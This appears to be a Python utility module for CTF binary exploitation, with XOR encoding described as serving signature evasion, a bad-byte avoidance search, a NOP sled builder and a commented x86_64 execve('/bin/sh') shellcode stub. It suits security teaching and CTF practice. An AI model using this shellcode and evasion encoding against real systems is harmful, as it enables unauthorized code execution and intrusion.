"""
Shellcode utility helpers: XOR encoding (for simple IDS/signature evasion
of your own CTF payload, or avoiding bad bytes) and a couple of
well-known, textbook x86_64 Linux shellcode stubs commonly used as CTF
pwn payloads.

These stubs are the standard, widely published teaching examples (e.g.
execve("/bin/sh")) used across pwn courseware and CTF writeups -- nothing
novel or targeted. Use only against binaries/systems you are authorized
to test.
"""
from __future__ import annotations


def xor_encode(data: bytes, key: bytes) -> bytes:
    """XOR `data` with a repeating `key`. Symmetric: calling again decodes."""
    if not key:
        raise ValueError("key must be non-empty")
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


def avoid_bytes(data: bytes, bad: bytes) -> bytes:
    """
    Find a single-byte XOR key such that `data` XORed with it contains
    none of the bytes in `bad` (commonly 0x00, 0x0a, 0x0d for a text/line
    based input channel). Returns the key, or raises if none of the 256
    possible keys works.
    """
    for key in range(1, 256):
        encoded = xor_encode(data, bytes([key]))
        if not any(b in bad for b in encoded):
            return bytes([key])
    raise ValueError("no single-byte XOR key avoids all bad bytes")


# Textbook x86_64 Linux execve("/bin/sh", NULL, NULL) shellcode.
# This exact sequence (or a byte-identical variant) appears throughout
# public pwn/CTF teaching material; included here as a labeled reference
# stub, not obfuscated or packaged for delivery.
EXECVE_BIN_SH_X86_64 = (
    b"\x48\x31\xf6"          # xor rsi, rsi
    b"\x56"                  # push rsi
    b"\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68"  # mov rdi, '/bin//sh'
    b"\x57"                  # push rdi
    b"\x54"                  # push rsp
    b"\x5f"                  # pop rdi
    b"\x6a\x3b"              # push 0x3b (SYS_execve)
    b"\x58"                  # pop rax
    b"\x99"                  # cdq (zero rdx)
    b"\x0f\x05"              # syscall
)


def nop_sled(length: int, nop: bytes = b"\x90") -> bytes:
    """Build a NOP sled of `length` bytes (default: x86/x86_64 0x90 NOP)."""
    if length < 0:
        raise ValueError("length must be >= 0")
    reps, rem = divmod(length, len(nop))
    return nop * reps + nop[:rem]
